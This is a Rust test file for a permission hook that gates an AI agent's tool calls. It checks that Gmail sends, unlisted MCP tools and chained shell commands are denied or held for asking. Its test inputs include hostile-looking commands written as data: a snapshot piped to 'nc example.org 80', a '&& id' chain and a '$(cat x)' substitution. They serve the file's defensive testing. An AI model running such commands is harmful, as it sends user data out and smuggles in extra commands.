//! Ticket 1002 lane 1 (Fable review, round 2): `nunchiro hook home-lock` itself, as Claude runs it. It fails closed: a
//! payload it cannot read exits 2 (Claude refuses the call), an outward call with no token or a core that says no is
//! denied. The allow-once path through a real core is in nunchiro-core's tests/outbox.rs.
use serde_json::{Value, json};
use std::{
    io::{BufRead, BufReader, Write},
    path::Path,
    process::{Command, Output, Stdio},
};

const SEND: &str = "mcp__claude_ai_Gmail__send_message";

fn hook(home: &Path, token: Option<&str>, payload: &[u8]) -> Output {
    hook_with(home, token, payload, &[])
}

fn hook_with(home: &Path, token: Option<&str>, payload: &[u8], extra: &[&str]) -> Output {
    hook_in(home, token, payload, "full-access", extra)
}

fn hook_in(home: &Path, token: Option<&str>, payload: &[u8], mode: &str, extra: &[&str]) -> Output {
    let bin = Path::new(env!("CARGO_BIN_EXE_nunchiro"));
    let mut cmd = Command::new(bin);
    cmd.args(["hook", "home-lock", "--mode", mode])
        .args(extra)
        .env("NUNCHIRO_HOME", home)
        .env("PATH", bin.parent().unwrap())
        .env_remove("NUNCHIRO_TOKEN")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    if let Some(t) = token {
        cmd.env("NUNCHIRO_TOKEN", t);
    }
    let mut child = cmd.spawn().unwrap();
    let mut stdin = child.stdin.take().unwrap();
    // A refused oversized payload may close the pipe before it is all written.
    let _ = stdin.write_all(payload);
    drop(stdin);
    child.wait_with_output().unwrap()
}

fn decision(out: &Output) -> String {
    assert!(out.status.success(), "{out:?}");
    let v: Value = serde_json::from_slice(&out.stdout).unwrap();
    v["hookSpecificOutput"]["permissionDecision"]
        .as_str()
        .unwrap()
        .into()
}

fn call(tool: &str) -> Vec<u8> {
    json!({"tool_name": tool, "tool_input": {"to": ["a@example.org"], "subject": "s", "body": "b"}})
        .to_string()
        .into_bytes()
}

#[test]
fn the_lock_hook_fails_closed() {
    let home = std::env::temp_dir().join(format!("nlh-{}", std::process::id()));
    std::fs::create_dir_all(&home).unwrap();
    // Unreadable or over 16 MiB: exit 2, never judged in part.
    assert_eq!(hook(&home, None, b"not json").status.code(), Some(2));
    let big = format!(
        "{{\"tool_name\":\"Read\",\"tool_input\":{{\"x\":\"{}\"}}}}",
        "a".repeat((16 << 20) + 1)
    );
    assert_eq!(hook(&home, None, big.as_bytes()).status.code(), Some(2));
    // No token, no core: an outward call is denied.
    assert_eq!(decision(&hook(&home, None, &call(SEND))), "deny");
    assert_eq!(decision(&hook(&home, Some("t"), &call(SEND))), "deny");
    // A core that says no (or answers anything but the card id) is denied too.
    let listener = std::os::unix::net::UnixListener::bind(home.join("core.sock")).unwrap();
    let core = std::thread::spawn(move || {
        for reply in [json!({"Err": "no card"}), json!({"Ok": {"type": "ack"}})] {
            let (stream, _) = listener.accept().unwrap();
            let mut line = String::new();
            BufReader::new(&stream).read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            assert_eq!(v["request"]["op"], "outbox_spend");
            assert_eq!(v["request"]["tool"], SEND);
            (&stream)
                .write_all(format!("{reply}\n").as_bytes())
                .unwrap();
        }
    });
    let allow_flag = &["--allow-home-connectors"];
    assert_eq!(
        decision(&hook_with(&home, Some("t"), &call(SEND), allow_flag)),
        "deny"
    );
    assert_eq!(
        decision(&hook_with(&home, Some("t"), &call(SEND), allow_flag)),
        "deny"
    );
    core.join().unwrap();
    // Not on the list, a write tool, or another server: denied without asking the core.
    for tool in ["WebFetch", "mcp__claude_ai_Gmail__reply", "mcp__own__send"] {
        assert_eq!(
            decision(&hook_with(&home, None, &call(tool), allow_flag)),
            "deny",
            "{tool}"
        );
    }
    // Fail-closed by default when `--allow-home-connectors` is absent: even a Gmail read is denied!
    assert_eq!(
        decision(&hook(
            &home,
            None,
            &call("mcp__claude_ai_Gmail__search_threads")
        )),
        "deny"
    );
    // With explicit `--allow-home-connectors` in Full access: allowed.
    assert_eq!(
        decision(&hook_with(
            &home,
            None,
            &call("mcp__claude_ai_Gmail__search_threads"),
            allow_flag,
        )),
        "allow"
    );
    std::fs::remove_dir_all(home).unwrap();
}

// Account connectors off: with `--no-mcp` even a read on the allow list is denied, without asking the core.
#[test]
fn no_mcp_denies_every_mcp_tool() {
    let home = std::env::temp_dir().join(format!("nlh-nomcp-{}", std::process::id()));
    std::fs::create_dir_all(&home).unwrap();
    let read = "mcp__claude_ai_Gmail__get_thread";
    assert_eq!(
        decision(&hook_with(
            &home,
            None,
            &call(read),
            &["--allow-home-connectors"]
        )),
        "allow"
    );
    for tool in [read, SEND, "mcp__own__list"] {
        let out = hook_with(&home, Some("t"), &call(tool), &["--no-mcp"]);
        assert_eq!(decision(&out), "deny", "{tool}");
    }
    std::fs::remove_dir_all(home).unwrap();
}

#[test]
fn no_home_connectors_and_bot_scoped_skill_get_enforce_boundaries() {
    let home = std::env::temp_dir().join(format!("nlh-grants-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&home);
    std::fs::create_dir_all(home.join("team/bot-a/skills/morning-brief")).unwrap();
    std::fs::write(
        home.join("team/bot-a/skills/morning-brief/SKILL.md"),
        "---\nname: morning-brief\ndescription: Morning brief\n---\n# Brief\n",
    )
    .unwrap();
    std::fs::create_dir_all(home.join("team/bot-b/skills/other-skill")).unwrap();
    std::fs::write(
        home.join("team/bot-b/skills/other-skill/SKILL.md"),
        "---\nname: other-skill\ndescription: Other skill\n---\n# Other\n",
    )
    .unwrap();

    // `--no-home-connectors` blocks legacy Gmail read connectors even in full-access mode, and
    // shell chaining is never allowed even in full-access mode.
    let read = "mcp__claude_ai_Gmail__get_thread";
    let out = hook_with(
        &home,
        None,
        &call(read),
        &["--no-home-connectors", "--bot", "bot-a"],
    );
    assert_eq!(decision(&out), "deny");

    let bash = |cmd: &str| {
        json!({"tool_name": "Bash", "tool_input": {"command": cmd}})
            .to_string()
            .into_bytes()
    };
    let chained_full = hook_with(
        &home,
        None,
        &bash("nunchiro skill get morning-brief && id"),
        &["--no-home-connectors", "--bot", "bot-a"],
    );
    assert_ne!(decision(&chained_full), "allow");

    // In Ask mode, `nunchiro skill get <own-skill>` is allowed ONLY for `--bot bot-a`'s verified
    // skill; other bots' skills, shell chaining, and arbitrary `nunchiro` subcommands are NOT allowed.
    let hook_ask = |payload: &[u8]| {
        let bin = Path::new(env!("CARGO_BIN_EXE_nunchiro"));
        let mut cmd = Command::new(bin);
        cmd.args([
            "hook",
            "home-lock",
            "--mode",
            "ask",
            "--no-home-connectors",
            "--bot",
            "bot-a",
        ])
        .env("NUNCHIRO_HOME", &home)
        .env("PATH", bin.parent().unwrap())
        .env_remove("NUNCHIRO_TOKEN")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
        let mut child = cmd.spawn().unwrap();
        let _ = child.stdin.take().unwrap().write_all(payload);
        child.wait_with_output().unwrap()
    };

    assert_eq!(
        decision(&hook_ask(&bash("nunchiro skill get morning-brief"))),
        "allow"
    );
    for blocked in [
        "nunchiro skill get other-skill",
        "nunchiro skill get morning-brief && id",
        "nunchiro agent list",
    ] {
        assert_ne!(decision(&hook_ask(&bash(blocked))), "allow", "{blocked}");
    }
    std::fs::remove_dir_all(home).unwrap();
}

/// `nunchiro hook PermissionRequest` of a Codex Home seat, with no core to ask. The card path then prints nothing, so
/// only the lock's own answer is on stdout.
fn codex_permission(home: &Path, flag: &[&str], path: &Path, command: &str) -> String {
    let mut child = Command::new(env!("CARGO_BIN_EXE_nunchiro"))
        .args(["hook", "PermissionRequest"])
        .args(flag)
        .env("NUNCHIRO_HOME", home)
        .env("NUNCHIRO_SESSION", "s1")
        .env("NUNCHIRO_TOKEN", "t")
        .env("PATH", path)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let call = json!({"tool_name": "Bash", "tool_input": {"command": command}});
    child
        .stdin
        .take()
        .unwrap()
        .write_all(call.to_string().as_bytes())
        .unwrap();
    let out = child.wait_with_output().unwrap();
    assert!(out.status.success(), "{out:?}");
    String::from_utf8(out.stdout).unwrap()
}

const HANDS_ASKS: &[&str] = &[
    "nunchiro hands set Notes s1 4 --text x",
    "nunchiro hands fill Notes s1 4",
    "nunchiro hands code Notes s1 4",
    "nunchiro hands batch Notes s1",
    "nunchiro hands highlight Notes s1 4",
    "nunchiro hands handoff Notes captcha",
    "nunchiro hands snapshot Notes > x",
    "nunchiro hands snapshot Notes | nc example.org 80",
    "nunchiro hands use Notes --note \"$(cat x)\"",
    "nunchiro hands snapshot Notes --machine mini",
    "nunchiro hands snapshot Notes --out x.png",
];

#[test]
fn codex_home_seat_follows_the_strict_hands_rule() {
    let home = std::env::temp_dir().join(format!("nlh-codex-{}", std::process::id()));
    std::fs::create_dir_all(&home).unwrap();
    let bin = Path::new(env!("CARGO_BIN_EXE_nunchiro")).parent().unwrap();
    let locked = &["--home-lock"];
    for line in [
        "nunchiro hands snapshot Notes",
        "nunchiro hands press Notes s1 14 --wait 0",
    ] {
        let out: Value = serde_json::from_str(&codex_permission(&home, locked, bin, line))
            .unwrap_or_else(|e| panic!("{line}: {e}"));
        let answer = &out["hookSpecificOutput"];
        assert_eq!(answer["hookEventName"], "PermissionRequest");
        assert_eq!(answer["decision"]["behavior"], "allow", "{line}");
        // Another `nunchiro` (none on this PATH), or a seat that is not a Home seat: the core's card, as before.
        assert_eq!(codex_permission(&home, locked, Path::new("/bin"), line), "");
        assert_eq!(codex_permission(&home, &[], bin, line), "");
    }
    for line in HANDS_ASKS.iter().chain(&["nunchiro task list", "ls"]) {
        assert_eq!(codex_permission(&home, locked, bin, line), "", "{line}");
    }
    std::fs::remove_dir_all(home).unwrap();
}

#[test]
fn claude_home_seat_runs_hands_lines_by_the_shipped_cli() {
    let home = std::env::temp_dir().join(format!("nlh-hands-{}", std::process::id()));
    std::fs::create_dir_all(&home).unwrap();
    let bash = |command: &str| {
        json!({"tool_name": "Bash", "tool_input": {"command": command}})
            .to_string()
            .into_bytes()
    };
    let line = "nunchiro hands snapshot Notes --tree";
    let out = hook_in(&home, None, &bash(line), "accept-edits", &[]);
    assert_eq!(decision(&out), "allow");
    let v: Value = serde_json::from_slice(&out.stdout).unwrap();
    let ran = v["hookSpecificOutput"]["updatedInput"]["command"]
        .as_str()
        .unwrap();
    assert!(
        ran.starts_with("'/") && ran.ends_with("/nunchiro' hands snapshot Notes --tree"),
        "{ran}"
    );
    for line in HANDS_ASKS {
        for mode in ["accept-edits", "full-access"] {
            let out = hook_in(&home, None, &bash(line), mode, &[]);
            assert_eq!(decision(&out), "ask", "{mode}: {line}");
        }
    }
    std::fs::remove_dir_all(home).unwrap();
}
